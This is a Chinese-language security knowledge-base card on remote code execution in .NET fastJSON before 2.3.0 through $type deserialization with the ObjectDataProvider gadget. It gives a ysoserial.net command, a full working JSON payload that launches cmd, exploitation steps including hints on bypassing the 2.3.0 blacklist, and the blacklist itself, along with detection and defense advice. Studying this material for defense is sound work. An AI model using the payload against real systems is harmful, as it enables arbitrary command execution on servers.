---
id: web-dotnet-deser-fastjson-type-objectdataprovider-rce
title: .NET fastJSON $type 多态反序列化：ObjectDataProvider gadget 命令执行，2.3.0 起 BlackListTypeChecking 黑名单拦截
type: scenario
domain: web
path: web/dotnet/deserialization
technique: dotnet-fastjson-type-objectdataprovider-rce
tags:
- dotnet
- deserialization
- fastjson
- objectdataprovider
- ysoserial-net
- type-confusion
- rce
cve: []
severity: high
confidence: high
affected_versions: fastJSON < 2.3.0（2.2.4 实测可利用；2.3.0 起内置 BlackListTypeChecking 黑名单拦截已知 gadget）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V898
  verified_at: '2026-11-17T10:27:20+08:00'
  notes: 已对照原文与 4 张截图核对：图01 fastJSON 性能对比、图02 VS 调试弹出计算器并抛 InvalidCastException（ObjectDataProvider -> Person，2.2.4 实测）、图03 commit diff 的 _blacklistTypes 六项（含 system.windows.data.objectdataprovider）、图04 2.3.0 抛 Black list type encountered 均与卡片一致；ysoserial.net payload 的 ObjectDataProvider/Process/ProcessStartInfo/MethodName=Start 与原文逐字段一致。affected_versions『< 2.3.0（2.2.4 实测；2.3.0 起 BlackListTypeChecking 拦截）』有原文明确依据（2.2.4 弹出 calc，2.3.0及以上抛黑名单异常）。黑名单绕过/未列出 gadget 已标注为推断、原文无 PoC。dedup 判 new。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-fastjson-type-objectdataprovider-rce/
draft: false
kb_aliases:
- fastJSON .NET 反序列化
- fastjson.net $type
- JSONParameters.BlackListTypeChecking
- ObjectDataProvider fastjson
- mgholam fastJSON
---

## 一句话结论

.NET 第三方 JSON 库 fastJSON 序列化时把类型信息写入 `$types`/`$type` 字段，反序列化时按 `$type` 反射实例化目标类型且（2.3.0 之前）没有类型白名单；当攻击者可控 JSON 传给 `JSON.ToObject` 时，用 ysoserial.net 生成 `ObjectDataProvider` 链（`ObjectInstance` 为 `Process`、`StartInfo.FileName=cmd`、`MethodName=Start`）即可执行任意命令。fastJSON 2.3.0 起作者加入 `JSONParameters.BlackListTypeChecking` 黑名单（含 `System.Windows.Data.ObjectDataProvider` 等），同一 payload 会被拒绝。

## 原理

- **类型信息随 JSON 传输**：fastJSON 的 `JSON.ToJSON(person)` 输出形如 `{"$types":{"Fastjson.NetSerializer.Person, Fastjson.NetSerializer, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null":"1"},"$type":"1","Name":"jack"}`——`$types` 把程序集限定类型名映射到编号，`$type` 指明当前对象的实际类型。这是为多态序列化设计的元数据。
- **反序列化按类型名实例化**：`JSON.ToObject<T>(json)`/`JSON.ToObject(json)` 解析 `$type` 后通过反射创建对应类型并赋值属性；2.3.0 之前不校验类型是否在白名单内，等价于「JSON 可控 = 任意类型实例化」。
- **ObjectDataProvider gadget**：WPF 的 `System.Windows.Data.ObjectDataProvider` 支持通过 `ObjectInstance`/`MethodName` 调用任意对象的方法。链为：`ObjectDataProvider`（MethodName=`Start`）→ `ObjectInstance`=`System.Diagnostics.Process` → `StartInfo`=`System.Diagnostics.ProcessStartInfo`（FileName=`cmd`，Arguments=`/c calc`）；反序列化过程中属性赋值触发 `Start`，进程被创建。
- **执行先于类型转换失败**：即使调用方期望 `Person` 类型，运行时在强转 `ObjectDataProvider`→`Person` 时抛 `InvalidCastException`，但 gadget 的副作用（启动计算器）在异常前已经完成——不能以「抛异常」判断利用失败。
- **2.3.0 黑名单**：`fastJSON/Reflection.cs` 中新增 `_blacklistTypes` 列表，包含 `system.configuration.install.assemblyinstaller`、`system.activities.presentation.workflowdesigner`、`system.windows.resourcedictionary`、`system.windows.data.objectdataprovider`、`system.windows.forms.bindingsource`、`microsoft.exchange.management.systemmanager.winforms.exchangesettingsprovider`；命中时抛 `Black list type encountered, possible attack vector when using $type: ...`。这是字符串黑名单式弱防御，与 Java fastjson 的 AutoType 黑名单类似，理论上存在绕过空间（原文未给出），不应视为彻底修复。
- **版本与审计**：是否可利用取决于 fastJSON 版本（<2.3.0 或未启用类型检查）以及 JSON 输入是否可控（`JSON.ToObject` 的入参来自请求/文件/消息等）。

## 触发条件

- 目标使用 fastJSON（.NET）2.3.0 之前版本，或 2.3.0+ 但未启用 `JSONParameters.BlackListTypeChecking`。
- 攻击者能控制传给 `JSON.ToObject`/`JSON.ToObject<T>` 的 JSON 文本（请求体、消息、文件等）。
- 目标环境具备 WPF 程序集（`PresentationFramework`，含 ObjectDataProvider）——Windows/.NET Framework 常见。
- 无额外的类型白名单/自定义绑定器限制。

## 利用步骤

1. 确认组件与版本：识别应用使用 fastJSON 且版本 < 2.3.0；确认 JSON 输入可控点。
2. 用 ysoserial.net 生成 payload：`ysoserial.exe -f fastjson -g ObjectDataProvider -c "calc"`（或自定义命令）。
3. 把生成的 JSON 作为反序列化输入提交（替换正常 JSON 内容）。
4. 观察命令执行（如弹出计算器）；若程序抛 `InvalidCastException` 但副作用已发生，说明利用成功。
5. 打 2.3.0+ 目标时先验证是否启用黑名单：同 payload 返回 `Black list type encountered` 即被拦截，需要另找未列入黑名单的 gadget。

## PoC

ysoserial.net 生成：

```text
ysoserial.exe -f fastjson -g ObjectDataProvider -c calc
```

生成结果（提交给 `JSON.ToObject`）：

```json
{
  "$types": {
    "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version = 4.0.0.0, Culture = neutral, PublicKeyToken = 31bf3856ad364e35": "1",
    "System.Diagnostics.Process, System, Version = 4.0.0.0, Culture = neutral, PublicKeyToken = b77a5c561934e089": "2",
    "System.Diagnostics.ProcessStartInfo, System, Version = 4.0.0.0, Culture = neutral, PublicKeyToken = b77a5c561934e089": "3"
  },
  "$type": "1",
  "ObjectInstance": {
    "$type": "2",
    "StartInfo": {
      "$type": "3",
      "FileName": "cmd",
      "Arguments": "/c calc"
    }
  },
  "MethodName": "Start"
}
```

调用侧示例：

```csharp
Person p = JSON.ToObject<Person>(File.ReadAllText("1.json")); // 抛 InvalidCastException，但 calc 已弹出
```

2.3.0+ 响应：

```text
System.Exception: 'Black list type encountered, possible attack vector when using $type: System.Windows.Data.ObjectDataProvider, PresentationFramework, Version = 4.0.0.0, Culture = neutral, PublicKeyToken = 31bf3856ad364e35'
```

## 变体与关联

- 与 Java 版 fastjson 的 AutoType 是不同产品但同一思路（JSON 中指定类型导致任意类型实例化），Java 侧见 [[web-java-deser-fastjson-autotype-descriptor-bypass-evolution]] 等 fastjson 系列卡。
- 其它 .NET gadget 可替换 ObjectDataProvider：`TextFormattingRunProperties`（见 [[web-dotnet-deser-textformattingrunproperties-xamlreader-odp-gadget]]）、`ActivitySurrogateSelector`（见 [[web-dotnet-deser-activitysurrogateselector-linq-assembly-load-gadget]]）、`TypeConfuseDelegate` 等；2.3.0 黑名单只覆盖部分类型，未列出的 gadget 是否可用取决于目标程序集与调用上下文（原文未验证）。
- 黑名单为字符串列表匹配类型名，理论上程序集名/版本变形或未列出的等价 gadget 可绕过，实战需逐目标验证（本条为推断，原文无 PoC）。
- 审计要点（原文）：关注 fastJSON 版本与 JSON 传入是否可控。

## 检测与防御

- 检测：JSON 中出现 `$types`/`$type` 且类型为 `System.Windows.Data.ObjectDataProvider`、`System.Diagnostics.Process` 等；fastJSON 抛出 `Black list type encountered`/`InvalidCastException` 且伴随进程创建（cmd/calc/powershell）。
- 防御：升级 fastJSON 到 2.3.0+ 并启用 `JSONParameters.BlackListTypeChecking`；不要反序列化不可信 JSON，或使用类型白名单/自定义绑定器（仅允许业务 DTO）；最小权限运行应用；监控子进程创建（WPF 业务进程不应创建 cmd/powershell）。
